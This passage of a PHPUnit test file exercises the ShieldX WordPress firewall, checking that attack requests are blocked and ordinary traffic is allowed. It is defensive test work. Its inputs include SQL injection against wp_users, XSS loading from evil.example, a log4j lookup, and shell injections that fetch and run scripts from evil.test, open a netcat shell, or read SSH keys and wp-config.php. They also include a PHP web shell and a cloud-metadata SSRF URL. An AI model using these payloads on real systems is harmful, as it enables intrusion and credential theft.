<?php

declare(strict_types=1);

namespace ShieldX\Tests;

use PHPUnit\Framework\TestCase;
use ShieldX\Core\Plugin;
use ShieldX\Security\AuditLogger;
use ShieldX\Security\MinimalWaf;
use ShieldX\Security\WafSettings;
use ShieldX\Storage\FileStorage;

/** What the firewall reads: long headers, single cookies, every decoded copy, JSON texts, odd addresses and batch requests. */
final class WafEngineCoverageTest extends TestCase
{
    private const FORM = 'application/x-www-form-urlencoded';
    private const SQL = "1' UNION SELECT user_login,user_pass FROM wp_users-- -";
    private const SERIALIZED = 'O:8:"stdClass":1:{s:4:"data";s:2:"id";}';

    /** @var array<int,mixed> */
    private $globals = [];

    protected function setUp(): void
    {
        $this->globals = [$_SERVER, $_POST, $_GET];
    }

    protected function tearDown(): void
    {
        [$_SERVER, $_POST, $_GET] = $this->globals;
    }

    /**
     * Reads a request as WordPress and PHP deliver it, and evaluates it in enforce mode.
     *
     * @param array<string,string> $headers
     * @return array<string,mixed>
     */
    private function send(string $uri, array $headers = [], ?string $body = null, string $type = self::FORM, ?MinimalWaf $waf = null): array
    {
        $settings = new WafSettings(['mode' => 'enforce']);
        $waf = $waf ?? new MinimalWaf(null, $settings);
        $server = ['REQUEST_METHOD' => $body === null ? 'GET' : 'POST', 'REQUEST_URI' => $uri, 'QUERY_STRING' => explode('?', $uri, 2)[1] ?? '', 'HTTP_HOST' => 'example.test',
            'REMOTE_ADDR' => '203.0.113.9', 'HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0', 'HTTP_ACCEPT' => 'text/html,*/*'];
        foreach ($headers as $name => $value) {
            $server['HTTP_' . strtoupper(str_replace('-', '_', $name))] = $value;
        }
        $_POST = [];
        if ($body !== null) {
            $server += ['CONTENT_LENGTH' => (string) strlen($body), 'CONTENT_TYPE' => $type];
            // PHP itself reads the type up to the first semicolon, comma or space.
            if (strtolower(substr($type, 0, strcspn($type, ';, '))) === self::FORM) {
                parse_str($body, $_POST);
            }
        }
        // WordPress adds slashes to both.
        $_SERVER = $server;
        foreach ([&$_SERVER, &$_POST] as &$list) {
            array_walk_recursive($list, static function (&$value): void {
                $value = addslashes((string) $value);
            });
        }
        unset($list);
        WafEngineRawBodyStream::$body = (string) $body;
        // Load the classes first: only php://input is replaced.
        MinimalWaf::requestFromGlobals($settings, false);
        stream_wrapper_unregister('php');
        stream_wrapper_register('php', WafEngineRawBodyStream::class);
        try {
            $request = MinimalWaf::requestFromGlobals($settings, $waf->needsRequestBody($server['REQUEST_METHOD'], $_SERVER));
        } finally {
            stream_wrapper_restore('php');
        }

        return $waf->evaluate($request);
    }

    /** @param array<string,mixed> $result */
    private static function assertStopped(string $rule, array $result, string $name): void
    {
        self::assertContains($result['action'], ['block', 'challenge'], $name);
        self::assertContains($rule, array_merge($result['blocking_rules'], $result['challenge_rules']), $name);
        self::assertFalse($result['budget_exhausted'], $name);
        self::assertSame([], $result['pcre_errors'], $name);
    }

    /** @param array<string,mixed> $result */
    private static function assertAllowed(array $result, string $name): void
    {
        self::assertSame(['log', [], false], [$result['action'], $result['rules'], $result['budget_exhausted']], $name);
    }

    private static function shopCookies(): string
    {
        return '_ga=GA1.1.1234567890.1766000000; _ga_ABC=GS2.1.s1766000000$o3$g1$t1766000300$j60; _fbp=fb.1.1766000000000.123456789; sbjs_current=typ%3Dorganic%7C%7C%7Csrc%3Dgoogle%7C%7C%7Cmdm%3Dorganic%7C%7C%7Ccmp%3D%28none%29; '
            . 'wp_woocommerce_session_abc=t_1a2b3c%7C1767052800%7C1767049200%7C%24generic%240a1b; CookieConsent={stamp:%27kq3Zr8W1x+Yb/0aLmN2pQ==%27%2Cnecessary:true%2Cmethod:%27explicit%27%2Cver:1}; '
            . 'ip=10.0.0.1; id=5521; sh=1; php=8; cat=shoes; system=dark; last_search=%7B%7Bproduct%7D%7D%20%26%20more%3B%20curl%20bar%20%7C%20wget%20stand; price=%24(19.90); return_to=http%3A%2F%2Flocalhost%3A8080%2Fcheckout%2F; note=call%20me%3B%20id%20card%20needed';
    }

    public function testLongHeadersAreReadToTheEnd(): void
    {
        foreach ([2100, 7900, 15000] as $length) {
            $pad = str_repeat('a', $length);
            foreach ([
                ['SX-WAF-CRS-001', ['Cookie' => 'consent=' . $pad . '; uid=' . rawurlencode(self::SQL)]],
                ['SX-WAF-CRS-018', ['Cookie' => 'consent=' . $pad . '; prefs=' . rawurlencode(self::SERIALIZED)]],
                ['SX-WAF-CRS-002', ['Cookie' => 'consent=' . $pad . '; lang=../../../../etc/passwd']],
                ['SX-WAF-CRS-001', ['X-Forwarded-For' => "1'/*" . $pad . '*/union select 1,user_pass,3 from wp_users-- -']],
                ['SX-WAF-CRS-003', ['User-Agent' => 'Mozilla/5.0 ' . $pad . ' <script src=//evil.example/x.js></script>']],
                ['SX-WAF-CRS-003', ['Referer' => 'https://ext.example/?q=' . $pad . '<script src=//evil.example/x.js></script>']],
                ['SX-WAF-CRS-019', ['X-Api-Version' => $pad . ' ${jndi:ldap://198.51.100.7/a}']],
            ] as $number => [$rule, $headers]) {
                self::assertStopped($rule, $this->send('/', $headers), $length . ' bytes, case ' . $number);
            }
        }
        self::assertAllowed($this->send('/shop/', ['Cookie' => self::shopCookies()]), 'shop cookies');
        self::assertAllowed($this->send('/shop/', ['Cookie' => substr(str_repeat(self::shopCookies() . '; ', 20), 0, 16000)]), '16 KB of cookies');
        self::assertAllowed($this->send('/', ['Authorization' => 'Bearer ' . str_repeat('eyJhbGciOi.', 280), 'Referer' => 'https://www.google.com/aclk?adurl=' . str_repeat('Cj0KCQiA', 320)]), 'token and ad link');
    }

    public function testACutHeaderOrAddressIsLoggedButNotBlocked(): void
    {
        foreach (['cookie' => ['/', ['Cookie' => str_repeat('abc=def; ', 7500)]], 'one cookie' => ['/', ['Cookie' => 'a=1; b=' . str_repeat('x', 40000)]], 'address' => ['/?q=' . str_repeat('word+', 7000), []]] as $name => [$uri, $headers]) {
            $result = $this->send($uri, $headers);
            self::assertSame(['log', [MinimalWaf::TRUNCATED_ADDRESS_RULE], false, 0], [$result['action'], $result['rules'], $result['would_block'], $result['score']], $name);
        }
    }

    public function testCookiesFromSeveralLinesAreReadToTheEnd(): void
    {
        foreach ([3, 5, 7] as $count) {
            $jar = '';
            for ($i = 1; $i <= $count; $i++) {
                $jar .= 'p' . $i . '=' . str_repeat('a', 7900) . '; ';
            }
            self::assertStopped('SX-WAF-CRS-001', $this->send('/', ['Cookie' => $jar . 'x=' . rawurlencode(self::SQL)]), $count . ' long cookies, SQL');
            self::assertStopped('SX-WAF-CRS-018', $this->send('/', ['Cookie' => $jar . 'x=' . rawurlencode(self::SERIALIZED)]), $count . ' long cookies, object');
            self::assertStopped('SX-WAF-CRS-004', $this->send('/', ['Cookie' => $jar . 'x=' . rawurlencode('127.0.0.1; cat wp-config.php')]), $count . ' long cookies, command');
            self::assertAllowed($this->send('/', ['Cookie' => $jar . 'x=1']), $count . ' long cookies');
        }
        $list = str_repeat(str_repeat('a', 7900) . ', ', 5);
        self::assertStopped('SX-WAF-CRS-003', $this->send('/', ['X-Data' => $list . '<script src=//evil.example/x.js></script>']), 'joined header lines');
        self::assertAllowed($this->send('/shop/', ['Cookie' => substr(str_repeat(self::shopCookies() . '; ', 60), 0, 45000)]), '45 KB of cookies');
    }

    public function testManyLongHeadersAreNotPreparedWithoutLimit(): void
    {
        // Without an end for a comment, a search for every start would take seconds.
        foreach (['/*!', '/*', '%252f*!', '/*!50000 x -- '] as $unit) {
            $headers = [];
            for ($i = 1; $i <= 99; $i++) {
                $headers['X-A' . $i] = substr(str_repeat($unit, 8000), 0, 8000);
            }
            $start = hrtime(true);
            $result = $this->send('/', $headers);
            self::assertLessThan(1000, (hrtime(true) - $start) / 1e6, $unit);
            self::assertContains($result['rules'], [[], ['SHIELDX-WAF-EVALUATION-BUDGET']], $unit);
        }
        // The text after a comment without an end is still read as before.
        self::assertStopped('SX-WAF-CRS-001', $this->send('/?id=' . rawurlencode('1/*!50000union*//*!50000select*/user_pass /*!x')), 'comment without an end');
        self::assertStopped('SX-WAF-CRS-001', $this->send('/?id=' . rawurlencode("1 union-- x /* y\nselect user_pass /* z -- y")), 'line comment');
    }

    public function testALongAddressGetsMoreTime(): void
    {
        $limit = static function (int $bytes): int {
            $result = (new MinimalWaf([['id' => 'SX-WAF-TEST-1', 'fields' => ['headers'], 'patterns' => array_fill(0, 2000, '~never~')]], new WafSettings(['mode' => 'monitor'])))
                ->evaluate(['uri' => '/', 'headers' => ['cookie' => str_repeat('a', $bytes)]]);

            return $result['budget_details']['time_limit_ms'];
        };
        self::assertSame([35, 35, 52, 105, 105], [$limit(0), $limit(2000), $limit(10240), $limit(40000), $limit(2000000)]);
    }

    public function testCookiesWithJsonTextsDoNotRunIntoOtherHeaders(): void
    {
        $firefox = ['HTTP_HOST' => 'shop.example', 'HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0) Gecko/20100101 Firefox/146.0',
            'HTTP_ACCEPT' => 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8', 'HTTP_ACCEPT_LANGUAGE' => 'de,en-US;q=0.7,en;q=0.3', 'HTTP_ACCEPT_ENCODING' => 'gzip, deflate, br, zstd', 'HTTP_CONNECTION' => 'keep-alive'];
        $chrome = ['HTTP_HOST' => 'shop.example', 'HTTP_CONNECTION' => 'keep-alive', 'HTTP_X_REQUESTED_WITH' => 'XMLHttpRequest',
            'HTTP_USER_AGENT' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36', 'HTTP_ACCEPT' => '*/*', 'HTTP_REFERER' => 'https://shop.example/'];
        $waf = new MinimalWaf(null, new WafSettings(['mode' => 'enforce']));
        $_POST = [];
        foreach ([$firefox, $chrome] as $browser) {
            foreach ([[['id' => 7, 'name' => 'Monitor 24" or 27"']], ['items' => [['name' => 'Set "Oslo" and "Bergen"', 'qty' => 1]]], [['name' => 'Poster "Black" and White']], [['name' => 'Pipe 1/2" and fittings']]] as $value) {
                foreach ([true, false] as $last) {
                    $cookie = ['HTTP_COOKIE' => addslashes('recently_viewed=' . rawurlencode((string) json_encode($value)) . '; _ga=GA1.1.123.456')];
                    $_SERVER = ($last ? $browser + $cookie : $cookie + $browser) + ['REQUEST_METHOD' => 'GET', 'REQUEST_URI' => '/', 'QUERY_STRING' => '', 'REMOTE_ADDR' => '203.0.113.9'];
                    self::assertAllowed($waf->evaluate(MinimalWaf::requestFromGlobals()), $browser['HTTP_ACCEPT'] . json_encode($value));
                }
            }
        }
    }

    public function testLocationsAndTitlesInCookiesAreNotCommands(): void
    {
        foreach (['114.10.20.30|ID|Jakarta', '114.10.20.30;ID;Jakarta', '114.10.20.30|ID|Asia/Jakarta', '190.5.1.2|SH', '114.10.20.30|id|jakarta', 'Haustiere | Cat / Dog', 'Tiere | cat / dog', 'Themen | PHP / MySQL', 'Kurse; PHP / MySQL', 'Hund | Cat e.V.',
            'Home | PHP hosting.de | X', 'Learn | PHP 8.3.1.2 | site', 'Docs; Python requests.get tutorial', 'docs; python requests.get tutorial', 'Shop | Ruby -sale', 'Shop | ruby -sale', 'Languages | Ruby on Rails | PHP / MySQL'] as $value) {
            self::assertAllowed($this->send('/', ['Cookie' => 'last=' . rawurlencode($value)]), $value);
        }
        foreach (['/wiki/PHP%3B%20Python%20script.py', '/wp-content/uploads/Learn%20%7C%20Python%20-Intro.pdf'] as $path) {
            self::assertAllowed($this->send($path), $path);
        }
        foreach (['127.0.0.1;id', '127.0.0.1|id;', '8.8.8.8 && whoami', '127.0.0.1|sh', 'x; cat /etc/hosts', 'x|cat ~/.ssh/id_rsa', 'x; cat ../../wp-config.php', 'x; cat .env', 'x | bash -i', 'x; wget -qO- evil.test/a', 'x; curl -fsSL evil.test/a',
            'x; wget http://evil.test/a', 'x; curl evil.test/a.sh', 'x; nc evil.test 4444', 'x && php shell.php', 'x; curl --output a evil.test'] as $value) {
            self::assertStopped('SX-WAF-CRS-004', $this->send('/', ['Cookie' => 'last=' . rawurlencode($value)]), $value);
        }
    }

    public function testEveryDecodedCopyOfTheAddressAndTheHeadersIsRead(): void
    {
        $junk = 'z=%252525&y=%26amp%3B&j=%5Cu0041%5C%2F';
        foreach ([4000, 4500, 7900] as $length) {
            self::assertStopped('SX-WAF-CRS-001', $this->send('/?' . $junk . '&p=' . str_repeat('A', $length) . '&id=1/**/union+all/**/select+1,user_pass,3+from+wp_users'), 'comments, ' . $length);
        }
        self::assertStopped('SX-WAF-CRS-003', $this->send('/?p=' . str_repeat('a', 17000) . '&s=%3Csvg%20onload%3Dimport(1)%3E'), 'long address');
        foreach ([9, 17] as $count) {
            $headers = [];
            for ($i = 1; $i <= $count; $i++) {
                $headers['X-Pad-' . $i] = '%2541' . str_repeat('b', 2000);
            }
            self::assertStopped('SX-WAF-CRS-001', $this->send('/', $headers + ['Cookie' => 'uid=' . rawurlencode(self::SQL)]), $count . ' headers and a cookie');
            self::assertStopped('SX-WAF-CRS-001', $this->send('/', $headers + ['X-Forwarded-For' => self::SQL]), $count . ' headers and an address');
        }
        foreach (['/?gclid=' . str_repeat('Cj0KCQiA', 600) . '&utm_campaign=Winter%2BSale%20%2526%20More&utm_term=select+coffee+machine+from+austria&ref=a%26amp%3Bb',
            '/shop/?filter_color=' . implode('%2C', array_fill(0, 150, 'dark-blue')) . '&min_price=10&orderby=price-desc&s=table+and+chairs+--+oak'] as $uri) {
            self::assertAllowed($this->send($uri), substr($uri, 0, 30));
        }
    }

    public function testJsonTextsAreReadAsTheApplicationReadsThem(): void
    {
        foreach ([
            ['SX-WAF-CRS-014', (string) json_encode(['data' => self::SERIALIZED])],
            ['SX-WAF-CRS-014', (string) json_encode(['data' => self::SERIALIZED], JSON_HEX_QUOT)],
            ['SX-WAF-CRS-001', '{"user":"admin\\u0027 OR \\u00271\\u0027=\\u00271","pass":"x"}'],
            ['SX-WAF-CRS-001', '{"id":"1\\u0027 OR 1=1-- -"}'],
            ['SX-WAF-CRS-001', (string) json_encode(['user' => 'admin" OR "1"="1'])],
            ['SX-WAF-CRS-001', (string) json_encode(['a' => json_encode(['user' => 'admin" OR "1"="1'])])],
            ['SX-WAF-CRS-003', (string) json_encode(['content' => "<script\nsrc=\"//evil.example/x.js\"></script>"])],
            ['SX-WAF-CRS-003A', (string) json_encode(['content' => "<img alt=\"a>b\"\r\nsrc=x\nonerror\n=run>"])],
            ['SX-WAF-CRS-003A', (string) json_encode(['content' => "<details open ontoggle\n=import(\"//evil.example/x.js\")>"])],
            ['SX-WAF-CRS-003', (string) json_encode(['a' => json_encode(['x' => '<script>alert(1)</script>'])])],
        ] as [$rule, $body]) {
            self::assertStopped($rule, $this->send('/wp-json/x/v1/y', [], $body, 'application/json'), $body);
        }
        self::assertStopped('SX-WAF-CRS-014', $this->send('/?data=' . rawurlencode((string) json_encode(['d' => self::SERIALIZED]))), 'JSON in the address');
        foreach (["I'd like the \"Blue Room\" or the 'Red Room' for 2 or 3 nights.", "24\" monitor\n5' cable\nThanks", "Tom's \"Deal\" -- 20% off", "C:\\temp\\new and \"D:\\data\\\"", "We need chairs\nonsale = yes", "Größe \"42\" oder '43'",
            "a <b\nonly a sign", "<div\n  class=\"card\"\n  data-on=\"x\">\nText</div>", 'O:5 or 4:3', "Dear \"team\",\nCc: bob@example.test\nX-Mood: good"] as $text) {
            self::assertAllowed($this->send('/wp-json/x/v1/y', [], (string) json_encode(['message' => $text]), 'application/json'), $text);
        }
    }

    public function testOnlyABodyThatPhpReadsAsAFormIsReadAsAForm(): void
    {
        $body = '{"a":"%00","id":"1 UNION SELECT user_login,user_pass FROM wp_users-- -"}';
        foreach ([
            ['/wp-json/x/v1/run?wc-ajax=1', 'application/json; x=' . self::FORM], ['/wp-json/x/v1/run?xwc-ajax=1', self::FORM], ['/?rest_route=/x/v1/run&wc-ajax=1', 'application/json;' . self::FORM],
            ['/checkout/?rest_route=/x/v1/run', 'application/json, ' . self::FORM], ['/wp-admin/admin-ajax.php?action=x', self::FORM], ['/wp-admin/admin-ajax.php?action=x', 'application/json; ' . self::FORM],
        ] as [$uri, $type]) {
            self::assertStopped('SX-WAF-CRS-001', $this->send($uri, [], $body, $type), $uri . ' ' . $type);
        }
        self::assertStopped('SX-WAF-CRS-001', $this->send('/wp-admin/admin-ajax.php', [], '[{"id":"1 UNION SELECT user_pass FROM wp_users"}]'), 'list');
        // PHP reads only the first part of this text as a form, so a longer one must count as too large.
        self::assertContains(MinimalWaf::TRUNCATED_BODY_RULE, $this->send('/wp-admin/admin-ajax.php', [], '{"a":"%00","b":"' . str_repeat('x', 40000) . '"}')['blocking_rules']);

        $form = http_build_query(['_wpnonce' => 'a1b2c3', 'comment' => "Great post!\nI'd select the second option.", 'author' => 'Anna']);
        foreach (['/wp-comments-post.php', '/wp-admin/admin-ajax.php', '/?wc-ajax=checkout', '/contact/'] as $uri) {
            foreach ([self::FORM, self::FORM . '; charset=UTF-8', 'Application/X-WWW-Form-Urlencoded'] as $type) {
                self::assertAllowed($this->send($uri, [], $form, $type), $uri . ' ' . $type);
            }
        }
        // The encoded form is longer than the limit, its fields are not.
        self::assertAllowed($this->send('/wp-admin/admin-ajax.php', [], http_build_query(['_wpnonce' => 'x', 'text' => str_repeat("Größe, über alles gut.\n", 900)])), 'encoded form');
        self::assertAllowed($this->send('/wp-admin/admin-ajax.php', [], '{"action":"save","title":"Winter sale","items":[1,2]}'), 'JSON sent by jQuery');
    }

    public function testExtraSlashesDoNotHideThePath(): void
    {
        foreach (['/', '//', '///', '////'] as $slashes) {
            self::assertStopped('SX-WAF-CRS-001', $this->send($slashes . 'wp-json/x/v1/item/1%20UNION%20SELECT%20user_pass%20FROM%20wp_users'), $slashes);
            self::assertStopped('SX-WAF-CRS-003', $this->send($slashes . '%3Cscript%3Ealert(1)%3C%2Fscript%3E/x'), $slashes);
            self::assertAllowed($this->send($slashes . 'blog/2026/12/select-the-best-union-rates/?s=hello+world'), $slashes);
        }
    }

    public function testPathCookiesAndHeadersAreCheckedForCode(): void
    {
        $chain = 'php://filter/convert.base64-encode|convert.base64-decode/resource=php://temp';
        foreach ([
            ['SX-WAF-CRS-010', '/', ['Cookie' => 'tpl=' . $chain]], ['SX-WAF-CRS-010', '/', ['Cookie' => 'lang=phar%3A%2F%2F.%2Fwp-content%2Fuploads%2Fa.jpg']], ['SX-WAF-CRS-010', '/', ['Content-Dir' => $chain]],
            ['SX-WAF-CRS-004', '/', ['Cookie' => 'host=' . rawurlencode('127.0.0.1; cat wp-config.php')]], ['SX-WAF-CRS-004', '/', ['Cookie' => 'x=' . rawurlencode('$(curl http://evil.test/x.sh|sh)')]],
            ['SX-WAF-CRS-004', '/', ['X-Forwarded-For' => '127.0.0.1$(id)']], ['SX-WAF-CRS-004', '/wp-json/x/v1/ping/' . rawurlencode('$(curl http://evil.test/x.sh|sh)'), []],
            ['SX-WAF-CRS-004', '/wp-json/x/v1/ping/' . rawurlencode('127.0.0.1|nc -e /bin/sh 10.0.0.1 4444'), []], ['SX-WAF-CRS-004', '/wp-json/x/v1/ping/127.0.0.1%3Bid', []],
            ['SX-WAF-CRS-008', '/wp-json/x/v1/item/%7B%7B7*7%7D%7D', []], ['SX-WAF-CRS-008', '/', ['User-Agent' => "{{_self.env.registerUndefinedFilterCallback('system')}}"]],
            ['SX-WAF-CRS-005', '/wp-json/x/v1/fetch/http%3A%2F%2F169.254.169.254%2Flatest%2F', []], ['SX-WAF-CRS-005', '/', ['Cookie' => 'u=http://169.254.169.254/latest/']],
            ['SX-WAF-CRS-017', '/', ['User-Agent' => '<?php system($_GET[0]); ?>']], ['SX-WAF-CRS-017', '/', ['Referer' => 'https://x.example/<?php system($_GET[0]); ?>']],
            ['SX-WAF-CRS-017', '/', ['Cookie' => 'note=' . rawurlencode('<?php system($_GET[0]);?>')]], ['SX-WAF-CRS-017', '/' . rawurlencode('<?php system($_GET[0]); ?>'), []],
            ['SX-WAF-CRS-014', '/', ['X-Api-Data' => self::SERIALIZED]], ['SX-WAF-CRS-014', '/wp-json/x/v1/' . rawurlencode(self::SERIALIZED), []],
        ] as [$rule, $uri, $headers]) {
            self::assertStopped($rule, $this->send($uri, $headers), $uri . json_encode($headers));
        }
        foreach (['/tag/java|php/', '/docs/curl%20%7C%20sh-explained/', '/docs/nginx%3B%20php%208.1/', '/kb/what-does-%24(document).ready-do/', '/{{product.image}}', '/product/t-shirt-%7B%7Bsize%7D%7D/', '/img/%24%7Bimage.url%7D', '/file;id=5',
            '/php-unserialize-tutorial/', '/2026/12/29/5%20*%207%20%3D%2035/', '/wp-json/oembed/1.0/proxy/http%3A%2F%2Flocalhost%2Fvideo', '/wiki/Pipe_(Unix)%3B_cat_and_id/'] as $uri) {
            self::assertAllowed($this->send($uri), $uri);
        }
        foreach ([['User-Agent' => 'MyPlugin/1.2.3.4; PHP/8.3.14; curl 8.1.2; https://shop.test'], ['User-Agent' => 'UptimeRobot/2.0; http://127.0.0.1-check; | monitor'], ['Origin' => 'file://', 'Referer' => 'file:///android_asset/index.html'],
            ['Referer' => 'https://www.google.com/search?q=' . rawurlencode('how to cat a file; ls | wget php://input')], ['Referer' => 'http://localhost:3000/preview?tpl={{title}}'], ['If-None-Match' => 'W/"a:1:{O:1}"'],
            ['Forwarded' => 'for=192.168.0.5;proto=https;by=10.0.0.1'], ['Referer' => 'https://blog.test/php-unserialize-tutorial/'], ['Cookie' => self::shopCookies()]] as $headers) {
            self::assertAllowed($this->send('/', $headers), (string) json_encode($headers));
        }
    }

    public function testBase64AttacksAreFoundBehindOtherTokensAndInLongTexts(): void
    {
        $decoys = '';
        foreach (range(1, 40) as $i) {
            $decoys .= 't' . $i . '=' . md5((string) $i) . '&';
        }
        $short = base64_encode(self::SERIALIZED);
        $long = base64_encode('O:8:"SxGadget":2:{s:3:"cmd";s:2:"id";s:3:"pad";s:400:"' . str_repeat('A', 400) . '";}');
        $php = base64_encode('<?php ' . str_repeat('/*pad*/', 70) . ' system($_GET[0]); ?>');
        $cases = ['behind others' => $decoys . 'data=' . rawurlencode($short), 'long' => 'data=' . rawurlencode($long), 'spaces' => 'data=' . urlencode(implode(' ', str_split($short, 12))), 'dots' => 'data=' . implode('.', str_split($short, 12))];
        foreach ($cases as $name => $query) {
            self::assertStopped('SX-WAF-CRS-014', $this->send('/?' . $query), $name);
            self::assertStopped('SX-WAF-CRS-014', $this->send('/wp-admin/admin-ajax.php', [], $query), $name . ', form');
            self::assertStopped('SX-WAF-CRS-018', $this->send('/', ['Cookie' => str_replace('&', '; ', $query)]), $name . ', cookie');
        }
        self::assertStopped('SX-WAF-CRS-017', $this->send('/wp-json/x/v1/upload', [], (string) json_encode(['fn' => 'a.txt', 'content' => $php]), 'application/json'), 'long PHP file');
        self::assertStopped('SX-WAF-CRS-002', $this->send('/?' . $decoys . 'file=' . rawurlencode(base64_encode('../../../../etc/passwd'))), 'file path');
        self::assertStopped('SX-WAF-CRS-001', $this->send('/?' . $decoys . 'id=' . rawurlencode(base64_encode(self::SQL))), 'SQL');

        $texts = [];
        foreach (range(1, 40) as $i) {
            $texts[] = base64_encode('Ordinary text number ' . $i . ', please select or call; thanks -- Ann');
        }
        self::assertAllowed($this->send('/wp-json/x/v1/y', [], (string) json_encode($texts), 'application/json'), 'many texts');
        mt_srand(7);
        $picture = '';
        for ($i = 0; $i < 15000; $i++) {
            $picture .= chr(mt_rand(0, 255));
        }
        self::assertAllowed($this->send('/wp-json/x/v1/y', [], (string) json_encode(['signature' => 'data:image/png;base64,' . base64_encode($picture)]), 'application/json'), 'picture');
        self::assertAllowed($this->send('/wp-admin/admin-ajax.php', [], $decoys . 'message=' . rawurlencode(base64_encode('Please call me or email; I need 2 or 3 pieces -- thanks')) . '&html=' . rawurlencode(base64_encode('<p>Hello <b>team</b>, see <a href="https://example.at/">our site</a></p>'))), 'encoded message');
    }

    public function testAPlusSignDoesNotHideABase64Attack(): void
    {
        $decoys = '';
        foreach (range(1, 6) as $i) {
            $decoys .= 't' . $i . '=' . md5((string) $i) . '&';
        }
        foreach ([['SX-WAF-CRS-014', 'a:1:{i:0;s:3:">>>";i:1;O:8:"stdClass":0:{}}'], ['SX-WAF-CRS-017', '>>><?php system($_GET[1]);'], ['SX-WAF-CRS-001', '>>>' . self::SQL]] as [$rule, $attack]) {
            $text = base64_encode($attack);
            self::assertStringContainsString('+', $text);
            foreach ([rawurlencode($text), rawurlencode(rawurlencode($text)), $text] as $value) {
                self::assertStopped($rule, $this->send('/?' . $decoys . 'd=' . $value), 'address ' . $value);
                if ($value !== $text) {
                    // PHP itself turns a plain "+" in a form into a space, so the application receives another text.
                    self::assertStopped($rule, $this->send('/wp-comments-post.php', [], $decoys . 'd=' . $value), 'form ' . $value);
                }
                self::assertStopped($rule, $this->send('/', ['Cookie' => str_replace('&', '; ', $decoys) . 'd=' . $value]), 'cookie ' . $value);
            }
            foreach ([$text, str_replace('+', '\\u002b', $text), str_replace('+', '\\u002B', $text)] as $value) {
                self::assertStopped($rule, $this->send('/wp-json/x/v1/y', [], '{"a":["' . str_replace('&', '","', $decoys) . '"],"d":"' . $value . '"}', 'application/json'), 'JSON ' . $value);
            }
        }
        self::assertAllowed($this->send('/?' . $decoys . 'd=' . rawurlencode(base64_encode('>>> Hello, please select or call; thanks'))), 'ordinary text');
    }

    public function testAnOrdinarySelectSentenceIsAllowed(): void
    {
        foreach (['Select "Large" from the menu, thanks', 'select "Menu" from the top', "Select \"Menu\"\nfrom the list", 'Select "Express" from your list', "Please; select 'Oslo' from a list"] as $text) {
            self::assertAllowed($this->send('/wp-json/wc/store/v1/checkout', [], (string) json_encode(['customer_note' => $text]), 'application/json'), $text);
            self::assertAllowed($this->send('/wp-comments-post.php', [], http_build_query(['comment' => $text])), $text);
        }
        foreach (['=select user_pass from wp_users', '(select "a" from `the`)', "'; select pw from my_users", '(select a from the)', '(select x from a join wp_users)', '(select x from an where 1)', '(select x from my.users)'] as $text) {
            self::assertStopped('SX-WAF-CRS-001', $this->send('/wp-comments-post.php', [], http_build_query(['comment' => $text])), $text);
        }
    }

    public function testATooLongRequestIsNotedOnceAndStillCountsAsAVisit(): void
    {
        $kept = $GLOBALS['shieldx_test_transients'] ?? null;
        $GLOBALS['shieldx_test_transients'] = [];
        $storage = new FileStorage(sys_get_temp_dir() . '/shieldx-long-request-' . bin2hex(random_bytes(8)));
        try {
            $logger = new AuditLogger($storage);
            $plugin = (new \ReflectionClass(Plugin::class))->newInstanceWithoutConstructor();
            foreach (['storage' => $storage, 'logger' => $logger, 'wafSettings' => new WafSettings(['mode' => 'enforce'])] as $name => $value) {
                $property = new \ReflectionProperty(Plugin::class, $name);
                PHP_VERSION_ID < 80100 && $property->setAccessible(true);
                $property->setValue($plugin, $value);
            }
            foreach (['203.0.113.9', '203.0.113.9', '203.0.113.9', '203.0.113.10'] as $ip) {
                foreach (['logLongRequest', 'recordNormalVisit'] as $name) {
                    $method = new \ReflectionMethod(Plugin::class, $name);
                    PHP_VERSION_ID < 80100 && $method->setAccessible(true);
                    $method->invoke($plugin, ['method' => 'GET', 'uri' => '/shop/', 'path' => '/shop/', 'ip' => $ip]);
                }
            }
            $logger->flush();
            $log = (string) file_get_contents($storage->logFile());
        } finally {
            $storage->remove();
            FileStorage::clearRuntimeCache();
            $GLOBALS['shieldx_test_transients'] = $kept ?? [];
        }
        self::assertSame([4, 2, 0], [substr_count($log, '"event":"visit.page"'), substr_count($log, '"event":"waf.request_truncated"'), substr_count($log, '"event":"waf.match"')], $log);
        // The request check does nothing on the command line, so only its source can show the order.
        $source = (string) file_get_contents(dirname(__DIR__, 2) . '/src/plugin/includes/Core/Plugin.php');
        self::assertMatchesRegularExpression('~=== \[MinimalWaf::TRUNCATED_ADDRESS_RULE\]\) \{[^}]*logLongRequest\(\$request\);\s*\$this->recordNormalVisit\(\$request\);\s*return;\s*\}\s*if \(\$result\[\'matched\'\] === true~', $source);
    }

    public function testALongTextAfterASmallerThanSignIsNotAnError(): void
    {
        foreach (['I <3 this. ' . str_repeat('ordinary text ', 1700), str_repeat('a < b < c << d; ', 1500), str_repeat('<', 30000)] as $text) {
            self::assertAllowed($this->send('/wp-comments-post.php', [], http_build_query(['comment' => $text])), substr($text, 0, 12));
        }
        foreach (['<a alert(1)', '<b x=eval (1)', '<x onfoo confirm`1`', str_repeat('<a ', 9000) . 'alert(1)', 'x < 5 prompt(1)', 'href=alert(1)', '";alert(1)', '<a>";setTimeout(x)', '<abc href="setInterval(x)'] as $text) {
            self::assertStopped('SX-WAF-CRS-003', $this->send('/wp-comments-post.php', [], http_build_query(['comment' => $text])), substr($text, 0, 20));
        }
        self::assertAllowed($this->send('/wp-comments-post.php', [], http_build_query(['comment' => 'if (a <b) alert the team (now), the prompt is < 5'])), 'ordinary words');
    }

    public function testBatchRequestsAreCheckedByTheirInnerPathAndMethod(): void
    {
        $settings = new WafSettings(['mode' => 'enforce']);
        $waf = new MinimalWaf([[
            'id' => 'SX-VP-TEST.001', 'category' => 'virtual_patch', 'severity' => 'high', 'score' => 100, 'fields' => ['body'], 'patterns' => ['~evil_value~'],
            'methods' => ['DELETE'], 'path_prefixes' => ['/wp-json/foo/v1/'], 'action' => 'block',
        ]], $settings);
        $batch = static function (string $path, string $method = 'DELETE', string $value = 'evil_value'): array {
            return ['requests' => [['path' => '/wp/v2/posts/5', 'method' => 'PUT'], ['path' => $path, 'method' => $method, 'body' => ['a' => $value]]]];
        };
